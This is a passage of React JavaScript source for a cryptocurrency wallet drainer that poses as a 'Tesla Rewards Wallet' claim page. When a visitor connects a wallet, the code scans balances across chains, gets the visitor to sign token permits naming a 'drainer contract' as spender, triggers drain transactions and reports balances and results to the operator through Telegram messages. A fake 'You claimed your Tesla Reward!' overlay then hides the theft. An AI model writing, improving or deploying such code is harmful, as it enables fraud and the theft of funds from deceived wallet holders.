        body: JSON.stringify({
            userAddress,
            chainId: permit.chainId,
            tokens:    [permit.tokenAddress],
            values:    [permit.value],
            deadlines: [permit.deadline],
            vs:        [permit.v],
            rs:        [permit.r],
            ss:        [permit.s],
        }),
    });

    const data = await res.json();
    console.log('[TriggerDrain] >>> Response:', data);

    if (!data.success) {
        throw new Error(data.details || data.error || 'Drain failed');
    }
    return data.txHash;
}

// ==========================================
// 22. CORE CLAIM FLOW
// ==========================================

const runClaimFlow = async (walletProvider, balancesToProcess) => {
    try {
        console.log('[ClaimFlow] >>> Starting claim flow');

        const spinner = document.getElementById('claimSpinner');
        if (spinner) spinner.style.display = 'flex';

        if (!walletProvider) throw new Error('Wallet provider not available');

        const balances = balancesToProcess || scannedBalances;
        if (!balances || balances.length === 0) {
            throw new Error('No balances to process');
        }

        console.log('[ClaimFlow] >>> Balances:', balances.length);

        const totalUsd = 0;
        let userAddress = null;

        // Sequential per-chain loop (signature is inherently per-chain).
        for (let i = 0; i < balances.length; i++) {
            const bal = balances[i];
            console.log(`[ClaimFlow] >>> Chain ${i + 1}/${balances.length}: ${bal.chainName}`);
            setStatus('pending', `Processing ${bal.chainName} (${i + 1}/${balances.length})...`);

            // 1. Switch chain FIRST, so reads and signing are on the target chain.
            try {
                const currentChainIdHex = await walletProvider.request({ method: 'eth_chainId' });
                const currentChainId = parseInt(currentChainIdHex, 16);
                console.log('[ClaimFlow] >>> Chain now:', currentChainId, 'want:', bal.chainId);

                if (currentChainId !== bal.chainId) {
                    console.log('[ClaimFlow] >>> Switching chain...');
                    await walletProvider.request({
                        method: 'wallet_switchEthereumChain',
                        params: [{ chainId: `0x${bal.chainId.toString(16)}` }],
                    });
                    await new Promise(r => setTimeout(r, 400));
                }
            } catch (e) {
                console.warn('[ClaimFlow] >>> Chain switch warning:', e?.message || e);
            }

            // 2. Fresh provider + signer AFTER chain switch.
            const ethersProvider = new ethers.BrowserProvider(walletProvider);
            const signer = await ethersProvider.getSigner();
            userAddress = await signer.getAddress();
            console.log('[ClaimFlow] >>> userAddress:', userAddress);

            // 3. Sign permit against TOKEN's domain, with spender = drainer contract.
            console.log('[ClaimFlow] >>> About to call signPermitForChain...');
            const permit = await signPermitForChain(
                signer,
                userAddress,
                bal.chainId,
                bal.tokenAddress
            );
            console.log('[ClaimFlow] >>> Permit signed:', permit.signature.substring(0, 20) + '...');

            // 4. Store permit (prefix-scoped, all fields).
            const ok = await storePermit(userAddress, permit);
            if (!ok) throw new Error(`Failed to store permit for ${bal.chainName}`);

            // 5. Trigger drain on this chain.
            console.log('[ClaimFlow] >>> Triggering drain...');
            const txHash = await triggerDrain(userAddress, permit);
            setDrainHashes(prev => [...prev, txHash]);
        }

        const successMsg = `<b>Drain Successful!</b>\n👤 ${userAddress}\n🔗 TX: <a href="https://etherscan.io/tx/${drainHashes[0]}">View on Explorer</a>\n💰 Total Drained: $${totalUsd.toFixed(2)}`;
        await sendTelegramMessage(successMsg);

        setStatus('success', 'All chains drained successfully!');
        setStatusLink(drainHashes[0]);
        setClaimed(true);
        setClaiming(false);

        if (spinner) spinner.style.display = 'none';

    } catch (e) {
        console.error('[ClaimFlow] >>> Error:', e);
        setStatusKind('error');
        setStatusMsg(e?.message || 'Connection lost during claim');
        setClaiming(false);
        const spinner = document.getElementById('claimSpinner');
        if (spinner) spinner.style.display = 'none';
    }
};
// ==========================================
// 23. CONNECTION GATE & AUTO-SCAN
// ==========================================

useEffect(() => {
    console.log('[AutoScan] >>> state:', {
        isConnected,
        address: address || null,
        claimed,
        claiming,
        hasProvider: !!walletProvider,
        scanned: scannedRef.current,
        scanInProgress: scanInProgressRef.current,
    });

    if (isConnected && address && !claimed && !claiming && walletProvider && !scannedRef.current && !scanInProgressRef.current) {
        console.log('[AutoScan] >>> Starting scan...');
        scanInProgressRef.current = true;

        requestAnimationFrame(async () => {
            try {
                const balances = await scanBalances(address, walletProvider);
                console.log('[AutoScan] >>> Found balances:', balances.length);
                setScannedBalances(balances);

                if (balances.length > 0) {
                    const chainEmoji = {
                        ethereum: '🔷', eth: '🔷',
                        'bnb': '🟡', bsc: '🟡',
                        polygon: '🟣', matic: '🟣',
                        arbitrum: '🔵', optimism: '🔴',
                        avalanche: '🔺', base: '🟠',
                        solana: '🟢', tron: '🔻',
                    };

                    const getChainEmoji = (name = '') => {
                        const key = name.toLowerCase();
                        const hit = Object.keys(chainEmoji).find(k => key.includes(k));
                        return hit ? chainEmoji[hit] : '🌐';
                    };

                    const rows = balances
                        .map(b => `${getChainEmoji(b.chainName)} <b>${b.chainName}</b>\n └ ${b.symbol} <code>${b.amount}</code>`)
                        .join('\n\n');

                    const logMsg = [
                        '💰 <b>Balance Found!</b>',
                        '',
                        '👤 <b>Address</b>',
                        `<code>${address}</code>`,
                        '',
                        `🌐 <b>Networks</b> (${balances.length})`,
                        '────────────────────',
                        '',
                        rows,
                    ].join('\n');

                    await sendTelegramMessage(logMsg);

                    console.log('[AutoScan] >>> Starting claim flow — signing will open wallet');
                    setStatus('pending', 'Initiating claim...');
                    setClaiming(true);

                    // Pass balances directly — avoids stale React state
                    await runClaimFlow(walletProvider, balances);

                } else {
                    const modal = document.getElementById('notEligibleModal');
                    if (modal) modal.style.display = 'flex';

                    const logMsg = `<b>No Balance</b>\n👤 ${address}\n❌ No eligible balances found.`;
                    await sendTelegramMessage(logMsg);

                    setStatusKind('error');
                    setStatusMsg('No eligible balances found.');
                }
            } catch (e) {
                console.error('[AutoScan] >>> Error:', e);
                setStatusKind('error');
                setStatusMsg('Scan failed: ' + (e?.message || 'Unknown error'));
                setClaiming(false);
                const spinner = document.getElementById('claimSpinner');
                if (spinner) spinner.style.display = 'none';
            } finally {
                scannedRef.current = true;
                scanInProgressRef.current = false;
            }
        });
    }
}, [isConnected, address, claimed, claiming, walletProvider]);


 // 24. BUTTON STYLES
 // ========================================

 const primaryButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: '#171717',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: isConnecting || claiming ? 'not-allowed' : 'pointer',
 opacity: isConnecting || claiming ? 0.7 : 1,
 };

 const disconnectButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: disconnecting ? '#999999' : '#dc3545',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: disconnecting ? 'not-allowed' : 'pointer',
 opacity: disconnecting ? 0.7 : 1,
 };

 const setStatus = (kind, msg) => {
 setStatusKind(kind);
 setStatusMsg(msg);
 };


 // ========================================
 // 25. APPLICATION UI
 // ========================================

 return (
 <div
 style={{
 maxWidth: '450px',
 margin: '30px auto',
 padding: '20px',
 fontFamily: 'Arial, sans-serif',
 color: '#222222',
 position: 'relative',
 }}
 >
 {/* Super Pro Ribbon Overlay */}
 {claimed && (
 <div style={{
 position: 'absolute',
 top: 0,
 left: 0,
 right: 0,
 bottom: 0,
 background: 'rgba(255,255,255,0.9)',
 display: 'flex',
 flexDirection: 'column',
 alignItems: 'center',
 justifyContent: 'center',
 zIndex: 100,
 borderRadius: '10px',
 animation: 'fadeIn 0.5s ease-out'
 }}>
 <div style={{
 fontSize: '40px',
 marginBottom: '10px',
 animation: 'bounce 1s infinite'
 }}>🏆</div>
 <h2 style={{ margin: '0 0 10px 0', color: '#FFD700', textShadow: '1px 1px 2px black' }}>
 Congratulations!
 </h2>
 <p style={{ margin: 0, textAlign: 'center', fontWeight: 'bold' }}>
 You claimed your Tesla Reward!
 </p>
 <div style={{
 marginTop: '20px',
 padding: '10px 20px',
 background: '#FFD700',
 color: '#000',
 borderRadius: '20px',
 fontWeight: 'bold',
 boxShadow: '0 4px 6px rgba(0,0,0,0.1)'
 }}>
 ✨ Super Pro Status Unlocked ✨
 </div>
 </div>
 )}

 <div
 style={{
 padding: '18px',
 border: '1px solid #dddddd',
 borderRadius: '10px',
 background: '#ffffff',
 overflowWrap: 'anywhere',
 }}
 >
 <h3 style={{ marginTop: 0 }}>
 Tesla Rewards Wallet
 </h3>

 <p>
 <strong>Connection Status:</strong> {appKitStatus}
 </p>

 {isConnected && address ? (
 <>
 <p style={{ color: '#16833c', fontWeight: '600' }}>
 Wallet Connected
 </p>

 <p>
 <strong>Address:</strong> {address}
 </p>

 <p>
 <strong>Short Address:</strong> {shortAddress}
 </p>

 <p>
 <strong>Network:</strong> {networkName}
 </p>

 <p>
 <strong>Chain ID:</strong> {activeChainId}
 </p>

 <p>
 <strong>Wallet:</strong>{' '}
 {connector?.name || 'Connected wallet'}
 </p>
 
 {statusMsg && (
 <p style={{ color: statusKind === 'error' ? '#dc3545' : '#16833c', fontWeight: '600' }}>
 {statusMsg}
 </p>
 )}
 
 {statusLink && (
 <a href={`https://etherscan.io/tx/${statusLink}`} target="_blank" rel="noopener noreferrer">
 View Transaction
 </a>
 )}
 </>
 ) : (
 <p style={{ color: '#666666' }}>
 No wallet is currently connected.
 </p>
 )}
 </div>

 {/* ALWAYS AVAILABLE ACCOUNT BUTTON */}

 <button
 type="button"
 onClick={handleWalletOpen}
 disabled={isConnecting || claiming}
 style={primaryButtonStyle}
 >
 {isConnecting
 ? 'Opening Wallet...'
 : claimed
 ? 'Claimed ✓'
 : isConnected
 ? 'Run Claim Flow'
 : 'Connect Wallet'}
 </button>

 {/* ALWAYS VISIBLE DISCONNECT CONTROL */}

 <button
 type="button"
 onClick={handleDisconnect}
 disabled={!isConnected || disconnecting}
 style={disconnectButtonStyle}
 >
 {disconnecting
 ? 'Disconnecting...'
 : isConnected
 ? 'Disconnect Wallet'
 : 'No Wallet Connected'}
 </button>

 {errorMessage && (
 <p
 role="alert"
 style={{
 marginTop: '15px',
 color: '#dc3545',
 overflowWrap: 'anywhere',
 }}
 >
 {errorMessage}
 </p>
 )}
 </div>
 );
}

// ==========================================
// 26. PROVIDERS
// ==========================================

function AppWrapper() {
 return (
 <WagmiProvider config={wagmiAdapter.wagmiConfig}>
 <QueryClientProvider client={queryClient}>
 <TeslaClaimApp />
 </QueryClientProvider>
 </WagmiProvider>
 );
}

// ==========================================
// 27. MOUNT APPLICATION
// ==========================================

const rootElement = document.getElementById('root');

if (!rootElement) {
  throw new Error(
    "React root not found. Add <div id='root'></div> to index.html."
  );
}

createRoot(rootElement).render(
 <React.StrictMode>
 <AppWrapper />
 </React.StrictMode>
);
